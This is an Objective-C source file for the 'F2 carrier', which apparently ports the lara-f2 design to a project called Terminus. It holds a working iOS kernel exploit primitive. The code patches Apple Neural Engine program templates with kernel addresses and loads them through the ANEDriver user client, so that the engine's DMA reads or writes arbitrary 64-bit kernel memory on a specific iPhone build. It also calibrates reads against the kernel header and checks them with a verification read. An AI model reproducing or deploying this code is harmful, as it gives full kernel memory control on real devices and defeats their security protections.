// F2 carrier implementation - lara-f2's ANE-compute read/write design, ported to
// Terminus's transport.  GPL-3.0, Terminus/lara-f2 credits preserved.
//
// The signed lara-f2 profile for iPhone16,1 / 24B119 (kernel UUID 29139CC0) supplies
// the ane_template data: the patch offsets into the h16 21-op/23-op templates, the
// read deltas, and the slot map.  The read constant C (0x39400) is a property of the
// h16 21-op template (the base constructor zeroes resource+0x200), stable across
// loads.
#import "f2_carrier.h"
#import <mach/mach.h>

// IOKit declarations (the IOKit headers are private on iOS; the functions live in
// the IOKit framework which is linked via the project's other IOKit usage).
typedef mach_port_t io_service_t;
typedef mach_port_t io_object_t;
typedef mach_port_t io_connect_t;
typedef mach_port_t io_iterator_t;
extern kern_return_t IOServiceOpen(io_service_t service, task_t owningTask,
    uint32_t type, io_connect_t *connect);
extern kern_return_t IOObjectRelease(io_object_t object);
extern kern_return_t IOServiceClose(io_connect_t connect);
extern kern_return_t IOConnectCallStructMethod(mach_port_t connection,
    uint32_t selector, const void *input, size_t inputCnt,
    void *output, size_t *outputCnt);
extern const mach_port_t kIOMainPortDefault;
#undef IOServiceMatching
extern io_iterator_t IOServiceGetMatchingService(mach_port_t mainPort,
    void *matching);
extern void *IOServiceMatching(const char *name);

// ---- lara-f2 signed profile: iPhone16,1 / 24B119 / 29139CC0 ----
// ane_template.read / .patch_offsets.read
static const uint32_t kF2ReadVSub        = 112;
static const uint32_t kF2ReadDelta20     = 8;
static const uint32_t kF2ReadDelta28     = 0xffffe178; // 4294959432
static const uint32_t kF2PoReadV64Lo     = 16828;
static const uint32_t kF2PoReadV64Hi     = 17136;
static const uint32_t kF2PoReadDelta20   = 17472;
static const uint32_t kF2PoReadDelta28   = 17780;
static const uint32_t kF2PoReadPX21Lo    = 16772;
static const uint32_t kF2PoReadPX21Hi    = 17080;
static const uint32_t kF2PoReadPX20Add   = 17388;
static const uint32_t kF2PoReadPX28Add   = 17696;
// ane_template.slots
static const uint32_t kF2SlotX21Lo       = 367;
static const uint32_t kF2SlotX21Hi       = 368;
static const uint32_t kF2SlotX20Lo       = 369;
static const uint32_t kF2SlotX20Hi       = 370;
static const uint32_t kF2SlotX20Add      = 373;
static const uint32_t kF2SlotX28Add      = 301;
// ane_template.write / .patch_offsets.write
static const uint32_t kF2WriteDelta20    = 0;
static const uint32_t kF2WriteDelta28    = 24;
static const uint32_t kF2PoWritePX20Lo   = 16772;
static const uint32_t kF2PoWritePX20Hi   = 17080;
static const uint32_t kF2PoWritePX21Lo   = 17388;
static const uint32_t kF2PoWritePX21Hi   = 17696;
static const uint32_t kF2PoWritePX28Add  = 18004;
static const uint32_t kF2PoWritePX20Add  = 18312;
static const uint32_t kF2PoWriteX20LoValue  = 16828;
static const uint32_t kF2PoWriteX20LoZero  = 16856;
static const uint32_t kF2PoWriteX20HiValue  = 17136;
static const uint32_t kF2PoWriteX20HiZero  = 17164;
static const uint32_t kF2PoWriteX21LoValue  = 17444;
static const uint32_t kF2PoWriteX21LoZero  = 17472;
static const uint32_t kF2PoWriteX21HiValue  = 17752;
static const uint32_t kF2PoWriteX21HiZero  = 17780;
static const uint32_t kF2PoWriteX28AddValue = 18088;
static const uint32_t kF2PoWriteX28AddZero = 18060;
static const uint32_t kF2PoWriteX20AddZero = 18368;
static const uint32_t kF2PoWriteX20AddZero2= 18396;
// ane_template.read
static const uint32_t kF2OutOffset       = 128;   // out+0x80 = the result
static const uint32_t kF2FinalOffset     = 8032;  // the C constant's location
// The read constant C is derived at runtime, lara-f2 style: read the kernel
// fileset header's first qword (0x0100000cfeedfacf) through a fresh model and
// subtract the known magic.  The static constant only seeds the derivation
// if the header read is somehow inconclusive.
#define kF2HeaderMagic 0x0100000cfeedfacfULL
static const uint64_t kF2SeedConstantC     = 0x39400;
// The kernel fileset mach-o header lives at the runtime fileset base
// (staticKernelBase - 0x8000); the caller supplies the runtime address.
static uint64_t gF2CalibratedC = 0;
static BOOL gF2Calibrated = NO;
static uint64_t gF2LoadSequence = 0;
// The known-content string's first qword ("com.appl" LE), for the
// verification read that distinguishes a working F2 path from a constant
// out+0x80 (a constant X calibrates C = X - magic, and every read then
// returns X - C = magic - exactly the 50FB4C3D/6A41D67A run signatures).
static const uint64_t kF2VerifyWord = 0x6c7070612e6d6f63ULL;

static NSMutableData *gF2ReadTemplate;   // 21-op f2leak_tpl_h16
static NSMutableData *gF2WriteTemplate;  // 23-op leak23_h16
static io_connect_t gF2Connection = MACH_PORT_NULL;
// Every live F2 program handle.  A program left mapped when the app dies
// keeps aned holding a DMA descriptor for a surface that is about to be
// torn down; the device's next sleep→wake resumes that DMA and faults the
// kernel physical aperture (the 022346 panic, kernel_task, 28 min after
// boot, WnR=0 translation fault inside AppleH16ANEInterface).  krw_deinit
// unloads every handle here before the transport quiesces.
static NSMutableArray<NSNumber *> *gF2LiveHandles;
static NSLock *gF2LiveHandlesLock;

static void F2TrackHandle(uint64_t handle) {
    if (!gF2LiveHandlesLock) {
        gF2LiveHandlesLock = [NSLock new];
        gF2LiveHandles = [NSMutableArray new];
    }
    [gF2LiveHandlesLock lock];
    [gF2LiveHandles addObject:@(handle)];
    [gF2LiveHandlesLock unlock];
}

static void F2UntrackHandle(uint64_t handle) {
    if (!gF2LiveHandlesLock) return;
    [gF2LiveHandlesLock lock];
    [gF2LiveHandles removeObject:@(handle)];
    [gF2LiveHandlesLock unlock];
}

@implementation KRWF2Load
@end

@implementation KRWF2Carrier

- (void)dealloc {
    [self unloadAllLivePrograms];
    [super dealloc];
}

- (void)unloadAllLivePrograms {
    if (!gF2LiveHandlesLock || gF2Connection == MACH_PORT_NULL) return;
    while (YES) {
        uint64_t handle = 0;
        [gF2LiveHandlesLock lock];
        if (gF2LiveHandles.count) {
            handle = gF2LiveHandles.firstObject.unsignedLongLongValue;
            [gF2LiveHandles removeObjectAtIndex:0];
        }
        [gF2LiveHandlesLock unlock];
        if (!handle) break;
        [self unloadProgram:handle];
    }
}

/* The ANEDriver sel0 channel also accepts the unload request: selector 0
 * with the handle is the program-execute call, so unloading goes through
 * the transport's unloadModel instead when available.  Direct fallback:
 * close and reopen the user client, which forces the driver to drop every
 * program instance this task owns. */
- (void)unloadProgram:(uint64_t)handle {
    /* ANEDriver user-client type 1 has no per-handle unload selector we
     * can call without the _ANEModel wrapper; dropping the connection is
     * the kernel-sanctioned way to release every program this task holds.
     * It runs at deinit/teardown when no further sel0 is in flight. */
    io_connect_t old = gF2Connection;
    gF2Connection = MACH_PORT_NULL;
    if (old != MACH_PORT_NULL) {
        IOServiceClose(old);
        io_service_t svc = IOServiceGetMatchingService(
            kIOMainPortDefault, IOServiceMatching("ANEDriver"));
        if (svc) {
            kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1,
                                             &gF2Connection);
            IOObjectRelease(svc);
            if (kr != KERN_SUCCESS) gF2Connection = MACH_PORT_NULL;
        }
    }
    [gF2LiveHandlesLock lock];
    [gF2LiveHandles removeAllObjects];
    [gF2LiveHandlesLock unlock];
}

- (NSURL *)templateURL:(NSString *)name {
    NSString *path = [NSBundle.mainBundle pathForResource:name ofType:nil];
    if (!path) path = [[NSBundle bundleForClass:self.class]
        pathForResource:name ofType:nil];
    return path ? [NSURL fileURLWithPath:path] : nil;
}

- (BOOL)prepareWithError:(NSError ** _Nullable)error {
    if (gF2ReadTemplate && gF2WriteTemplate) return YES;
    NSData *r = [NSData dataWithContentsOfURL:
        [self templateURL:@"f2leak_tpl_h16.hwx"]];
    NSData *w = [NSData dataWithContentsOfURL:
        [self templateURL:@"leak23_h16.hwx"]];
    if (!r || r.length < 0x4800 || !w || w.length < 0x4800) {
        if (error) *error = [NSError errorWithDomain:@"KRWF2Carrier" code:1
            userInfo:@{NSLocalizedDescriptionKey:
                @"F2 templates are missing from the app bundle"}];
        return NO;
    }
    gF2ReadTemplate = [r mutableCopy];
    gF2WriteTemplate = [w mutableCopy];
    // The raw ANEDriver user client for the sel0 struct call.  The program
    // handles are device-global, so a fresh connection works with handles
    // loaded through the app's ANEClient wrapper.
    if (gF2Connection == MACH_PORT_NULL) {
        io_service_t svc = IOServiceGetMatchingService(
            kIOMainPortDefault, IOServiceMatching("ANEDriver"));
        if (svc) {
            kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1,
                                             &gF2Connection);
            IOObjectRelease(svc);
            if (kr != KERN_SUCCESS) gF2Connection = MACH_PORT_NULL;
        }
    }
    if (gF2Connection == MACH_PORT_NULL) {
        if (error) *error = [NSError errorWithDomain:@"KRWF2Carrier" code:2
            userInfo:@{NSLocalizedDescriptionKey:
                @"ANEDriver user client could not be opened"}];
        return NO;
    }
    return YES;
}

- (uint64_t)sel0:(uint64_t)programHandle {
    uint8_t in[0x88];
    memset(in, 0, sizeof in);
    memcpy(in, &programHandle, sizeof programHandle);
    uint8_t out[0x88];
    memset(out, 0xcc, sizeof out);
    size_t outSize = sizeof out;
    kern_return_t kr = IOConnectCallStructMethod(gF2Connection, 0, in,
        sizeof in, out, &outSize);
    if (kr != KERN_SUCCESS) return 0;
    uint64_t out80 = 0;
    memcpy(&out80, out + kF2OutOffset, sizeof out80);
    return out80;
}

/* Calibrate C by reading the kernel fileset mach-o header, lara-f2's
 * approach: the first qword is the known constant 0x0100000cfeedfacf, so
 * C = out80 - magic.  Two header reads must agree, otherwise the seed
 * constant is used (and a caller-side verification still applies). */
- (BOOL)calibrateWithHeaderAddress:(uint64_t)headerVA
                     programLoader:(KRWF2Load * _Nullable (^)(NSData *,
                                        NSString *,
                                        NSError ** _Nullable))loader
                             error:(NSError ** _Nullable)error {
    uint64_t first = 0, second = 0;
    for (int attempt = 0; attempt < 2; ++attempt) {
        uint64_t V = headerVA - kF2ReadVSub;
        uint32_t cl = (uint32_t)V, ch = (uint32_t)(V >> 32);
        uint8_t *cb = (uint8_t *)gF2ReadTemplate.mutableBytes;
        memcpy(cb + kF2PoReadPX21Lo, &(uint32_t){kF2SlotX21Lo}, 4);
        memcpy(cb + kF2PoReadPX21Hi, &(uint32_t){kF2SlotX21Hi}, 4);
        memcpy(cb + kF2PoReadPX20Add, &(uint32_t){kF2SlotX20Add}, 4);
        memcpy(cb + kF2PoReadPX28Add, &(uint32_t){kF2SlotX28Add}, 4);
        memcpy(cb + kF2PoReadV64Lo, &cl, 4);
        memcpy(cb + kF2PoReadV64Hi, &ch, 4);
        memcpy(cb + kF2PoReadDelta20, &(uint32_t){kF2ReadDelta20}, 4);
        memcpy(cb + kF2PoReadDelta28, &(uint32_t){kF2ReadDelta28}, 4);
        /* Every load uses a unique tag: aned keys its compiled-program cache
         * on path+key, and a reused key can hand back a program compiled for
         * a previous target (F2 patches the template per operation). */
        NSString *tag = [NSString stringWithFormat:@"f2cal-%llu",
            (unsigned long long)++gF2LoadSequence];
        KRWF2Load *load = loader(gF2ReadTemplate, tag, error);
        if (!load.programHandle) return NO;
        F2TrackHandle(load.programHandle);
        uint64_t outc = [self sel0:load.programHandle];
        if (load.unload) load.unload();
        F2UntrackHandle(load.programHandle);
        if (!outc) {
            if (error) *error = [NSError errorWithDomain:@"KRWF2Carrier"
                code:5 userInfo:@{NSLocalizedDescriptionKey:
                @"F2 calibration sel0 failed for the header read"}];
            return NO;
        }
        if (attempt == 0) first = outc; else second = outc;
    }
    if (first == second && first != 0) {
        gF2CalibratedC = first - kF2HeaderMagic;
        gF2Calibrated = YES;
        return YES;
    }
    if (error) *error = [NSError errorWithDomain:@"KRWF2Carrier" code:5
        userInfo:@{NSLocalizedDescriptionKey:
        [NSString stringWithFormat:
            @"F2 calibration header reads disagreed (%llx vs %llx); "
            "kernel header not at the supplied address",
            (unsigned long long)first, (unsigned long long)second]}];
    return NO;
}

- (BOOL)read64AtAddress:(uint64_t)T
                  value:(uint64_t *)value
                 headerVA:(uint64_t)headerVA
          programLoader:(KRWF2Load * _Nullable (^)(NSData *, NSString *,
                                                 NSError ** _Nullable))loader
                  error:(NSError ** _Nullable)error {
    if (!gF2ReadTemplate || !loader) return NO;
    /* One-time calibration BEFORE the caller's read: the kernel fileset
     * header's first qword is a known constant, so C is derived at runtime
     * and every caller read returns correct data. */
    if (!gF2Calibrated &&
        ![self calibrateWithHeaderAddress:headerVA
                            programLoader:loader error:error]) {
        return NO;
    }
    /* Verification read: a known-content kernel string must come back with
     * its known first qword.  A constant out+0x80 (DMA not reading the
     * target, or the address patch not reaching the program) calibrates
     * itself to return exactly the header magic for every address - this
     * read catches that failure mode and reports the observed word. */
    {
        uint64_t verifyVA = KRWF2VerifyStaticVA + (headerVA + 0x8000 -
            0xfffffff00700c000ULL);
        // The caller's slide is already baked into headerVA's runtime base;
        // recover the runtime string address from it.
        uint64_t Vv = verifyVA - kF2ReadVSub;
        uint32_t wl = (uint32_t)Vv, wh = (uint32_t)(Vv >> 32);
        uint8_t *vb = (uint8_t *)gF2ReadTemplate.mutableBytes;
        memcpy(vb + kF2PoReadV64Lo, &wl, 4);
        memcpy(vb + kF2PoReadV64Hi, &wh, 4);
        memcpy(vb + kF2PoReadDelta20, &(uint32_t){kF2ReadDelta20}, 4);
        memcpy(vb + kF2PoReadDelta28, &(uint32_t){kF2ReadDelta28}, 4);
        NSString *vtag = [NSString stringWithFormat:@"f2v-%llu",
            (unsigned long long)++gF2LoadSequence];
        KRWF2Load *vload = loader(gF2ReadTemplate, vtag, error);
        if (vload.programHandle) {
            F2TrackHandle(vload.programHandle);
            uint64_t vout = [self sel0:vload.programHandle];
            if (vload.unload) vload.unload();
            F2UntrackHandle(vload.programHandle);
            uint64_t vword = vout ? vout - gF2CalibratedC : 0;
            fprintf(stderr,
                "F2 VERIFY static=%016llx word=%016llx expected=%016llx %s\n",
                (unsigned long long)verifyVA, (unsigned long long)vword,
                (unsigned long long)kF2VerifyWord,
                vword == kF2VerifyWord ? "OK" : "MISMATCH");
            if (vword != kF2VerifyWord) {
                if (error) *error = [NSError errorWithDomain:@"KRWF2Carrier"
                    code:6 userInfo:@{NSLocalizedDescriptionKey:
                    [NSString stringWithFormat:
                        @"F2 verification read mismatch: word=%016llx "
                        "expected=%016llx (out+0x80 looks constant; the "
                        "address patch is not reaching the program)",
                        (unsigned long long)vword,
                        (unsigned long long)kF2VerifyWord]}];
                return NO;
            }
        }
    }
    uint64_t V = T - kF2ReadVSub;
    uint32_t vlo = (uint32_t)V, vhi = (uint32_t)(V >> 32);
    uint8_t *b = (uint8_t *)gF2ReadTemplate.mutableBytes;
    // The planar-map plane-id slots (per-build, from the signed profile).
    memcpy(b + kF2PoReadPX21Lo, &(uint32_t){kF2SlotX21Lo}, 4);
    memcpy(b + kF2PoReadPX21Hi, &(uint32_t){kF2SlotX21Hi}, 4);
    memcpy(b + kF2PoReadPX20Add, &(uint32_t){kF2SlotX20Add}, 4);
    memcpy(b + kF2PoReadPX28Add, &(uint32_t){kF2SlotX28Add}, 4);
    memcpy(b + kF2PoReadV64Lo, &vlo, 4);
    memcpy(b + kF2PoReadV64Hi, &vhi, 4);
    memcpy(b + kF2PoReadDelta20, &(uint32_t){kF2ReadDelta20}, 4);
    memcpy(b + kF2PoReadDelta28, &(uint32_t){kF2ReadDelta28}, 4);
    /* Unique tag per load (see calibrateWithHeaderAddress): a reused
     * aned cache key can serve a program compiled for a stale target. */
    NSString *tag = [NSString stringWithFormat:@"f2r-%llu",
        (unsigned long long)++gF2LoadSequence];
    KRWF2Load *load = loader(gF2ReadTemplate, tag, error);
    if (!load.programHandle) return NO;
    F2TrackHandle(load.programHandle);
    uint64_t out80 = [self sel0:load.programHandle];
    /* lara-f2's lifetime: sel0 first, unload after - the scheduled unload
     * must not recycle the program (and its result buffer) before sel0. */
    if (load.unload) load.unload();
    F2UntrackHandle(load.programHandle);
    if (!out80) {
        if (error) *error = [NSError errorWithDomain:@"KRWF2Carrier" code:3
            userInfo:@{NSLocalizedDescriptionKey:
                @"sel0 call failed for the read model"}];
        return NO;
    }
    if (value) *value = out80 - gF2CalibratedC;
    return YES;
}
- (BOOL)write64AtAddress:(uint64_t)T
                   value:(uint64_t)V
           programLoader:(KRWF2Load * _Nullable (^)(NSData *, NSString *,
                                                  NSError ** _Nullable))loader
                   error:(NSError ** _Nullable)error {
    if (!gF2WriteTemplate || !loader) return NO;
    uint8_t *b = (uint8_t *)gF2WriteTemplate.mutableBytes;
    uint32_t tlo = (uint32_t)T, thi = (uint32_t)(T >> 32);
    uint32_t vlo = (uint32_t)V, vhi = (uint32_t)(V >> 32);
    uint32_t z = 0;
    uint32_t p0 = kF2SlotX20Lo, p1 = kF2SlotX20Hi;
    uint32_t p2 = kF2SlotX21Lo, p3 = kF2SlotX21Hi;
    uint32_t p4 = kF2SlotX28Add, p5 = kF2SlotX20Add;
    uint32_t d18 = kF2WriteDelta28, d20 = kF2WriteDelta20;
    memcpy(b + kF2PoWritePX20Lo, &p0, 4);
    memcpy(b + kF2PoWriteX20LoValue, &tlo, 4);
    memcpy(b + kF2PoWriteX20LoZero, &z, 4);
    memcpy(b + kF2PoWritePX20Hi, &p1, 4);
    memcpy(b + kF2PoWriteX20HiValue, &thi, 4);
    memcpy(b + kF2PoWriteX20HiZero, &z, 4);
    memcpy(b + kF2PoWritePX21Lo, &p2, 4);
    memcpy(b + kF2PoWriteX21LoValue, &vlo, 4);
    memcpy(b + kF2PoWriteX21LoZero, &z, 4);
    memcpy(b + kF2PoWritePX21Hi, &p3, 4);
    memcpy(b + kF2PoWriteX21HiValue, &vhi, 4);
    memcpy(b + kF2PoWriteX21HiZero, &z, 4);
    memcpy(b + kF2PoWritePX28Add, &p4, 4);
    memcpy(b + kF2PoWriteX28AddZero, &z, 4);
    memcpy(b + kF2PoWriteX28AddValue, &d18, 4);
    memcpy(b + kF2PoWritePX20Add, &p5, 4);
    memcpy(b + kF2PoWriteX20AddZero, &d20, 4);
    memcpy(b + kF2PoWriteX20AddZero2, &d20, 4);
    NSString *tag = [NSString stringWithFormat:@"f2w-%llu",
        (unsigned long long)++gF2LoadSequence];
    KRWF2Load *load = loader(gF2WriteTemplate, tag, error);
    if (!load.programHandle) return NO;
    F2TrackHandle(load.programHandle);
    /* The write executes during the model load (the 23-op program's DMA
     * performs the store) - lara-f2's kwrite64 unloads immediately after
     * the load with no sel0 call. */
    if (load.unload) load.unload();
    F2UntrackHandle(load.programHandle);
    return YES;
}

@end
